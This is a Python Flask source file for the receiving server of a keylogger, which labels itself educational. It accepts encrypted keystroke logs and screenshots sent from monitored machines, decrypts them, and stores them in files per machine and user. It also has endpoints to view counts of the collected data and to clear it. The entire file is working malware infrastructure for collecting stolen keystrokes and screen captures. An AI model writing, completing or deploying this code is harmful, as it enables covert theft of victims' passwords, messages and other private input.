from flask import Flask, request, jsonify
import json
from datetime import datetime
import os
from cryptography.fernet import Fernet
from config import *

app = Flask(__name__)
fernet = Fernet(ENCRYPTION_KEY)

# Store received data
received_logs = []
received_screenshots = []

def decrypt_data(encrypted_data):
    """Decrypt received data"""
    try:
        return fernet.decrypt(encrypted_data.encode()).decode()
    except:
        return "Decryption failed"

@app.route('/logs', methods=['POST'])
def receive_logs():
    """Endpoint to receive logs from keylogger"""
    try:
        data = request.get_json()
        
        if data['type'] == 'keystrokes':
            # Decrypt and store keystrokes
            decrypted_logs = decrypt_data(data['logs'])
            
            log_entry = {
                'timestamp': data['timestamp'],
                'machine': data['machine'],
                'user': data['user'],
                'logs': decrypted_logs,
                'received_at': datetime.now().isoformat()
            }
            
            received_logs.append(log_entry)
            
            # Save to file
            save_to_file(log_entry)
            
            print(f"Received logs from {data['machine']} ({data['user']})")
            
        elif data['type'] == 'screenshot' and 'screenshot' in data:
            # Handle screenshot
            screenshot_data = {
                'timestamp': data['timestamp'],
                'machine': data['machine'],
                'user': data['user'],
                'received_at': datetime.now().isoformat()
            }
            
            received_screenshots.append(screenshot_data)
            
            # Save screenshot
            save_screenshot(data['screenshot'], data['machine'], data['timestamp'])
            
            print(f"Received screenshot from {data['machine']}")
        
        return jsonify({'status': 'success'}), 200
        
    except Exception as e:
        print(f"Error processing logs: {e}")
        return jsonify({'status': 'error'}), 500

def save_to_file(log_entry):
    """Save logs to file"""
    filename = f"logs_{log_entry['machine']}.txt"
    try:
        with open(filename, "a", encoding="utf-8") as f:
        
            f.write(f"\n{'='*50}\n")
            f.write(f"Machine: {log_entry['machine']}\n")
            f.write(f"User: {log_entry['user']}\n")
            f.write(f"Received: {log_entry['received_at']}\n")
            f.write(f"{'='*50}\n")
            f.write(log_entry['logs'])
            f.write("\n")
    except Exception as e:
        print(f"Error saving to file: {e}")

def save_screenshot(screenshot_data, machine, timestamp):
    """Save screenshot to file"""
    if not os.path.exists('screenshots'):
        os.makedirs('screenshots')
    
    try:
        import base64
        from PIL import Image
        import io
        
        # Decode and save image
        img_data = base64.b64decode(screenshot_data)
        img = Image.open(io.BytesIO(img_data))
        
        filename = f"screenshots/{machine}_{timestamp.replace(':', '-')}.jpg"
        img.save(filename, 'JPEG')
        
    except Exception as e:
        print(f"Error saving screenshot: {e}")

@app.route('/data', methods=['GET'])
def get_data():
    """Endpoint to view collected data"""
    return jsonify({
        'logs_count': len(received_logs),
        'screenshots_count': len(received_screenshots),
        'last_update': datetime.now().isoformat()
    })

@app.route('/clear', methods=['POST'])
def clear_data():
    """Endpoint to clear collected data"""
    received_logs.clear()
    received_screenshots.clear()
    return jsonify({'status': 'cleared'})

if __name__ == '__main__':
    print("Educational Keylogger Receiver Started")
    print(f"Listening on http://{SERVER_IP}:{SERVER_PORT}")
    print("Endpoints:")
    print("  POST /logs - Receive logs from keylogger")
    print("  GET  /data - View collected data statistics")
    print("  POST /clear - Clear collected data")
    print("=" * 50)
    
    app.run(host=SERVER_IP, port=SERVER_PORT, debug=True)